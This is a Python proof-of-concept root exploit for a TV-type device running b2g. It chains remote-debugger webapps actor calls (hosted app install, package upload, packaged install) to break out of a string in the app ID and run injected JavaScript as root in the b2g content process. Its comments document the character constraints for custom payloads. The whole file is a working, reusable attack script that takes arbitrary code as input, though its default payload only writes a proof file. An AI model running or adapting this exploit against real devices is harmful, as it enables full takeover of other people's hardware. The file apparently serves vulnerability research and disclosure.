#!/usr/bin/env python3
# Verified root PoC for the TX-55EXW584.
#
# Injects a chrome frame-script payload into the (uid-0) b2g content process via the
# webappsActor installPackagedApp string breakout. See ../README.md.
#
# Copy to /tmp first (it imports bridge_client from /tmp), keep rdp_bridge.py running,
# then:  python3 -I /tmp/root_exec.py '<CODE>'
#
# CODE constraints (enforced below):
#   - no '/'            (build slashes with String.fromCharCode(47))
#   - no '[' or ']'     (breaks URL parse of the crafted manifestURL)
#   - no spaces/"{}<>\  and len("');"+CODE+";('@host") <= 255
# Default CODE writes '/tmp/rootproof' = 'ROOT-OK' as root.

import sys, json, time, io, zipfile
sys.path.insert(0, '/tmp')
from bridge_client import req

CODE = sys.argv[1] if len(sys.argv) > 1 else (
    "var C=Components,S=String.fromCharCode(47),"
    "O=C.utils.import('resource:'+S+S+'gre'+S+'modules'+S+'osfile.jsm').OS;"
    "O.File.writeAtomic(S+'tmp'+S+'rootproof',new TextEncoder().encode('ROOT-OK'));")

ts = int(time.time()) % 100000
host = "hx%05d" % ts          # unique host per run; reuse makes frames unreliable
hid = "hs%05d" % ts           # hosted-app registry id (any fresh value)
AID = "');" + CODE + ";('@" + host
MU = "app://" + AID + "/manifest.webapp"

if "/" in CODE:
    sys.exit("CODE must not contain '/'")
if "[" in CODE or "]" in CODE:
    sys.exit("CODE must not contain '[' or ']'")
if len(AID) > 255:
    sys.exit("AID too long (%d > 255); shorten CODE or host" % len(AID))
# Print byte counts so the log does not include the full inputs.
print("CODE %d bytes, AID %d bytes, host %s" % (len(CODE), len(AID), host))

# 1) hosted app whose manifestURL is the exact packaged manifestURL; launch -> live frame
man = {"name": "P", "version": "1.0", "launch_path": "/index.html", "type": "web"}
params = {"appId": hid, "manifest": man,
          "metadata": {"origin": "app://" + host, "manifestURL": MU,
                       "installOrigin": "app://" + host}}
print("hosted:", json.dumps(req({"op": "webapps", "type": "install", "params": params,
                                 "want": ["appId", "error"], "timeout": 15}).get("packets"))[:160])
req({"op": "webapps", "type": "launch", "params": {"manifestURL": MU},
     "want": ["error"], "timeout": 10})
time.sleep(3)
r = req({"op": "webapps", "type": "getAppActor", "params": {"manifestURL": MU},
         "want": ["actor", "error"], "timeout": 10})
if not any(isinstance(p.get("actor"), dict) for p in r.get("packets", [])):
    sys.exit("no frame created: " + json.dumps(r.get("packets"))[:300])

# 2) minimal valid package, uploaded through the file-upload actor
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("manifest.webapp",
               json.dumps({"name": "X", "version": "1.0",
                           "launch_path": "/index.html", "type": "web"}))
data = buf.getvalue()
up = next((p["actor"] for p in req({"op": "webapps", "type": "uploadPackage",
                                    "params": {"bulk": False}, "want": ["actor"],
                                    "timeout": 10}).get("packets", [])
           if isinstance(p.get("actor"), str)), None)
if not up:
    sys.exit("upload actor missing")
for off in range(0, len(data), 4096):
    req({"op": "raw", "to": up, "type": "chunk",
         "params": {"chunk": data[off:off + 4096].decode("latin-1")},
         "want": ["written"], "timeout": 10})
req({"op": "raw", "to": up, "type": "done", "params": {}, "want": ["__x__"], "timeout": 2})

# 3) packaged install with appId == AID: matches the frame and breaks out of jar.path
print("packaged:", json.dumps(req({"op": "webapps", "type": "install",
                                   "params": {"appId": AID, "upload": up},
                                   "want": ["appId", "error"], "timeout": 20}).get("packets"))[:220])
print("payload delivered (chrome frame script in the uid-0 content process)")
